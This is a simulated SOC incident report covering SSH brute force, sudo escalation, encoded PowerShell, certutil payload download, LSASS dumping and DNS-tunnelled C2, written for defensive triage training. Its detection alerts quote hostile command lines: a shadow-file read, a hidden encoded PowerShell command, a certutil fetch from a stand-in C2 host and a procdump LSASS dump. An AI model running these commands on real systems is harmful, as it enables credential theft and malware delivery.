# Incident Investigation Report — INC-2026-001

**Title:** [SIMULATION] Operation Midnight Pivot — SSH Brute Force, Privilege Escalation & C2 Beaconing
**Severity:** CRITICAL | **Status:** Investigating | **Assignee:** Harikrishnaa S (SOC Tier-2)
**Generated At:** 2026-12-16T06:11:20.210333+00:00

## 1. Executive Summary
Simulated multi-stage intrusion scenario demonstrating end-to-end SOC triage: external SSH credential brute force from 198.51.100.77 against bastion-lnx-01, unauthorized sudo privilege escalation, lateral pivot to win-fin-ws04 with encoded PowerShell execution, DNS tunneling/C2 resolution to c2-sync.malicious-sim.example, and outbound exfiltration.

## 2. MITRE ATT&CK Techniques Observed
T1003.001, T1027, T1041, T1059.001, T1071.001, T1071.004, T1105, T1110.001, T1140, T1548.003, T1571

## 3. Correlated Entities
- **hosts**: bastion-lnx-01, suricata-perimeter-01, win-fin-ws04, zeek-sensor-01
- **users**: CORP\ops_admin, ops_admin, root
- **src_ips**: 10.24.10.44, 198.51.100.77
- **processes**: certutil.exe, powershell.exe, procdump64.exe, sshd, sudo
- **file_hashes**: e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855
- **dst_ips**: 10.24.0.53, 203.0.113.42
- **domains**: a9f4c2e18b7d60f3e2a19c8d7b6a5f40.c2-sync.malicious-sim.example, a9f4c2e18b7d60f3e2a19c8d7b6a5f41.c2-sync.malicious-sim.example, a9f4c2e18b7d60f3e2a19c8d7b6a5f42.c2-sync.malicious-sim.example, a9f4c2e18b7d60f3e2a19c8d7b6a5f43.c2-sync.malicious-sim.example, c2-sync.malicious-sim.example

## 4. Linked Detection Alerts (18)
- **[HIGH] Repeated SSH Authentication Failures (Brute Force)** (`sx-001-ssh-brute-force`) — Threshold triggered: 5 matching events within 300s (threshold >= 5) grouped by src_ip=198.51.100.77. Sample match: event_action='ssh_login_failed'; outcome='failure'. (First seen: 2026-12-16T02:10:00)
- **[CRITICAL] Multi-Stage Intrusion Chain Correlated Within 30-Minute Window** (`sx-012-multistage-correlation`) — Multi-stage correlation detected 2 distinct indicators (sx-001-ssh-brute-force, sx-002-linux-sudo-sensitive) within 1800s linked via shared entities (198.51.100.77, bastion-lnx-01, ops_admin, root). (First seen: 2026-12-16T02:10:00)
- **[HIGH] Suspicious Sudo Privilege Escalation Accessing Credential Files** (`sx-002-linux-sudo-sensitive`) — Rule 'Suspicious Sudo Privilege Escalation Accessing Credential Files' matched 1 event(s) on criteria: event_action='sudo_command'; command_line|contains="/bin/bash -c 'cat /etc/shadow'". (First seen: 2026-12-16T02:11:23)
- **[CRITICAL] Encoded or Hidden PowerShell Command Execution** (`sx-004-encoded-powershell`) — Rule 'Encoded or Hidden PowerShell Command Execution' matched 1 event(s) on criteria: process_name|endswith='powershell.exe'; command_line|contains='powershell.exe -NoP -NonI -W Hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA'. (First seen: 2026-12-16T02:16:00)
- **[CRITICAL] Multi-Stage Intrusion Chain Correlated Within 30-Minute Window** (`sx-012-multistage-correlation`) — Multi-stage correlation detected 4 distinct indicators (sx-004-encoded-powershell, sx-005-certutil-ingress, sx-006-lsass-credential-dump, sx-007-nonstandard-c2-port) within 1800s linked via shared entities (CORP\ops_admin, win-fin-ws04). (First seen: 2026-12-16T02:16:00)
- **[HIGH] Living-off-the-Land Payload Download via Certutil** (`sx-005-certutil-ingress`) — Rule 'Living-off-the-Land Payload Download via Certutil' matched 1 event(s) on criteria: process_name|endswith='certutil.exe'; command_line|contains='certutil.exe -urlcache -split -f http://c2-sync.malicious-sim.example/stage/update.bin C:\\Users\\Public\\update.bin'. (First seen: 2026-12-16T02:16:25)
- **[CRITICAL] Multi-Stage Intrusion Chain Correlated Within 30-Minute Window** (`sx-012-multistage-correlation`) — Multi-stage correlation detected 3 distinct indicators (sx-005-certutil-ingress, sx-006-lsass-credential-dump, sx-007-nonstandard-c2-port) within 1800s linked via shared entities (CORP\ops_admin, win-fin-ws04). (First seen: 2026-12-16T02:16:25)
- **[CRITICAL] Suspicious LSASS Memory Access or Credential Dump Utility** (`sx-006-lsass-credential-dump`) — Rule 'Suspicious LSASS Memory Access or Credential Dump Utility' matched 1 event(s) on criteria: command_line|contains='procdump64.exe -ma lsass.exe lsass.dmp'. (First seen: 2026-12-16T02:17:10)
- **[CRITICAL] Multi-Stage Intrusion Chain Correlated Within 30-Minute Window** (`sx-012-multistage-correlation`) — Multi-stage correlation detected 2 distinct indicators (sx-006-lsass-credential-dump, sx-007-nonstandard-c2-port) within 1800s linked via shared entities (CORP\ops_admin, win-fin-ws04). (First seen: 2026-12-16T02:17:10)
- **[HIGH] Unexpected Outbound Connection to Common C2 Non-Standard Port** (`sx-007-nonstandard-c2-port`) — Rule 'Unexpected Outbound Connection to Common C2 Non-Standard Port' matched 1 event(s) on criteria: dst_port=4444. (First seen: 2026-12-16T02:17:35)
- **[CRITICAL] Multi-Stage Intrusion Chain Correlated Within 30-Minute Window** (`sx-012-multistage-correlation`) — Multi-stage correlation detected 3 distinct indicators (sx-007-nonstandard-c2-port, sx-009-dns-tunneling, sx-010-large-outbound-exfil) within 1800s linked via shared entities (10.24.10.44, 203.0.113.42, CORP\ops_admin, win-fin-ws04). (First seen: 2026-12-16T02:17:35)
- **[CRITICAL] High or Critical Suricata Perimeter IDS Alert** (`sx-008-suricata-ids-alert`) — Rule 'High or Critical Suricata Perimeter IDS Alert' matched 1 event(s) on criteria: event_action='ids_alert'; severity='critical'. (First seen: 2026-12-16T02:18:00)
- **[HIGH] Suspicious C2 Domain or Staging URL Observed in Telemetry** (`sx-011-suspicious-c2-staging`) — Rule 'Suspicious C2 Domain or Staging URL Observed in Telemetry' matched 1 event(s) on criteria: url|contains='http://c2-sync.malicious-sim.example/stage/update.bin'. (First seen: 2026-12-16T02:18:12)
- **[HIGH] Suspicious High-Entropy Long Subdomain DNS Tunneling Activity** (`sx-009-dns-tunneling`) — Threshold triggered: 4 matching events within 300s (threshold >= 4) grouped by src_ip=10.24.10.44. Sample match: domain|re='a9f4c2e18b7d60f3e2a19c8d7b6a5f40.c2-sync.malicious-sim.example'. (First seen: 2026-12-16T02:18:30)
- **[CRITICAL] Multi-Stage Intrusion Chain Correlated Within 30-Minute Window** (`sx-012-multistage-correlation`) — Multi-stage correlation detected 3 distinct indicators (sx-007-nonstandard-c2-port, sx-009-dns-tunneling, sx-010-large-outbound-exfil) within 1800s linked via shared entities (10.24.0.53, 10.24.10.44, zeek-sensor-01). (First seen: 2026-12-16T02:18:30)
- **[HIGH] Unexpected Outbound Connection to Common C2 Non-Standard Port** (`sx-007-nonstandard-c2-port`) — Rule 'Unexpected Outbound Connection to Common C2 Non-Standard Port' matched 1 event(s) on criteria: dst_port=4444. (First seen: 2026-12-16T02:22:00)
- **[HIGH] Large Outbound Network Data Transfer (Potential Exfiltration)** (`sx-010-large-outbound-exfil`) — Rule 'Large Outbound Network Data Transfer (Potential Exfiltration)' matched 1 event(s) on criteria: bytes_sent|gt=18500000. (First seen: 2026-12-16T02:22:00)
- **[CRITICAL] Multi-Stage Intrusion Chain Correlated Within 30-Minute Window** (`sx-012-multistage-correlation`) — Multi-stage correlation detected 2 distinct indicators (sx-007-nonstandard-c2-port, sx-010-large-outbound-exfil) within 1800s linked via shared entities (10.24.10.44, 203.0.113.42, zeek-sensor-01). (First seen: 2026-12-16T02:22:00)

## 5. Threat Intelligence Matches (13)
- `198.51.100.77` (ip) matched via **SentinelX Simulated STIX 2.1 Feed** (confidence: 85%, freshness: fresh). *Note: TI matches require corroboration and do not independently prove compromise.*
- `198.51.100.77` (ip) matched via **SentinelX Simulated STIX 2.1 Feed** (confidence: 85%, freshness: fresh). *Note: TI matches require corroboration and do not independently prove compromise.*
- `198.51.100.77` (ip) matched via **SentinelX Simulated STIX 2.1 Feed** (confidence: 85%, freshness: fresh). *Note: TI matches require corroboration and do not independently prove compromise.*
- `198.51.100.77` (ip) matched via **SentinelX Simulated STIX 2.1 Feed** (confidence: 85%, freshness: fresh). *Note: TI matches require corroboration and do not independently prove compromise.*
- `198.51.100.77` (ip) matched via **SentinelX Simulated STIX 2.1 Feed** (confidence: 85%, freshness: fresh). *Note: TI matches require corroboration and do not independently prove compromise.*
- `e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855` (sha256) matched via **SentinelX Simulated STIX 2.1 Feed** (confidence: 75%, freshness: fresh). *Note: TI matches require corroboration and do not independently prove compromise.*
- `e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855` (sha256) matched via **SentinelX Simulated STIX 2.1 Feed** (confidence: 75%, freshness: fresh). *Note: TI matches require corroboration and do not independently prove compromise.*
- `203.0.113.42` (ip) matched via **SentinelX Simulated STIX 2.1 Feed** (confidence: 92%, freshness: fresh). *Note: TI matches require corroboration and do not independently prove compromise.*
- `203.0.113.42` (ip) matched via **SentinelX Simulated STIX 2.1 Feed** (confidence: 92%, freshness: fresh). *Note: TI matches require corroboration and do not independently prove compromise.*
- `203.0.113.42` (ip) matched via **SentinelX Simulated STIX 2.1 Feed** (confidence: 92%, freshness: fresh). *Note: TI matches require corroboration and do not independently prove compromise.*
- `c2-sync.malicious-sim.example` (domain) matched via **SentinelX Simulated STIX 2.1 Feed** (confidence: 88%, freshness: fresh). *Note: TI matches require corroboration and do not independently prove compromise.*
- `http://c2-sync.malicious-sim.example/stage/update.bin` (url) matched via **SentinelX Simulated STIX 2.1 Feed** (confidence: 80%, freshness: fresh). *Note: TI matches require corroboration and do not independently prove compromise.*
- `203.0.113.42` (ip) matched via **SentinelX Simulated STIX 2.1 Feed** (confidence: 92%, freshness: fresh). *Note: TI matches require corroboration and do not independently prove compromise.*

## 6. Evidence Timeline (17 Events)
- `2026-12-16T02:10:00` | `linux_auth` | `ssh_login_failed` | host=bastion-lnx-01 user=root src=198.51.100.77 dst=-
- `2026-12-16T02:10:05` | `linux_auth` | `ssh_login_failed` | host=bastion-lnx-01 user=root src=198.51.100.77 dst=-
- `2026-12-16T02:10:10` | `linux_auth` | `ssh_login_failed` | host=bastion-lnx-01 user=root src=198.51.100.77 dst=-
- `2026-12-16T02:10:15` | `linux_auth` | `ssh_login_failed` | host=bastion-lnx-01 user=root src=198.51.100.77 dst=-
- `2026-12-16T02:10:20` | `linux_auth` | `ssh_login_failed` | host=bastion-lnx-01 user=ops_admin src=198.51.100.77 dst=-
- `2026-12-16T02:11:23` | `linux_auth` | `sudo_command` | host=bastion-lnx-01 user=ops_admin src=- dst=-
- `2026-12-16T02:16:00` | `sysmon` | `process_creation` | host=win-fin-ws04 user=CORP\ops_admin src=- dst=-
- `2026-12-16T02:16:25` | `sysmon` | `process_creation` | host=win-fin-ws04 user=CORP\ops_admin src=- dst=-
- `2026-12-16T02:17:10` | `sysmon` | `process_access` | host=win-fin-ws04 user=CORP\ops_admin src=- dst=-
- `2026-12-16T02:17:35` | `sysmon` | `network_connection` | host=win-fin-ws04 user=CORP\ops_admin src=10.24.10.44 dst=203.0.113.42
- `2026-12-16T02:18:00` | `suricata` | `ids_alert` | host=suricata-perimeter-01 user=- src=10.24.10.44 dst=203.0.113.42
- `2026-12-16T02:18:12` | `suricata` | `http_request` | host=suricata-perimeter-01 user=- src=10.24.10.44 dst=203.0.113.42
- `2026-12-16T02:18:30` | `zeek` | `zeek_dns` | host=zeek-sensor-01 user=- src=10.24.10.44 dst=10.24.0.53
- `2026-12-16T02:18:38` | `zeek` | `zeek_dns` | host=zeek-sensor-01 user=- src=10.24.10.44 dst=10.24.0.53
- `2026-12-16T02:18:46` | `zeek` | `zeek_dns` | host=zeek-sensor-01 user=- src=10.24.10.44 dst=10.24.0.53
- `2026-12-16T02:18:54` | `zeek` | `zeek_dns` | host=zeek-sensor-01 user=- src=10.24.10.44 dst=10.24.0.53
- `2026-12-16T02:22:00` | `zeek` | `zeek_conn` | host=zeek-sensor-01 user=- src=10.24.10.44 dst=203.0.113.42

## 7. Analyst Notes (1)
- **SOC Tier-2 Analyst** (2026-12-16T06:11:20.200222): Initial triage complete. Correlated SSH brute force on bastion-lnx-01 with subsequent encoded PowerShell execution on win-fin-ws04 and Suricata/Zeek C2 traffic to 203.0.113.42. All containment recommendations are staged for human approval (no automated destructive action).

## 8. Recommended Containment Actions (Human Approval Required)
- [ ] Isolate host win-fin-ws04 from corporate VLAN *(Status: pending_human_approval)*
- [ ] Reset credentials and revoke active SSH sessions for account ops_admin *(Status: pending_human_approval)*
- [ ] Add 198.51.100.77 and 203.0.113.42 to perimeter firewall watch/block list *(Status: pending_human_approval)*
- [ ] Sinkhole domain c2-sync.malicious-sim.example at internal DNS resolver *(Status: pending_human_approval)*
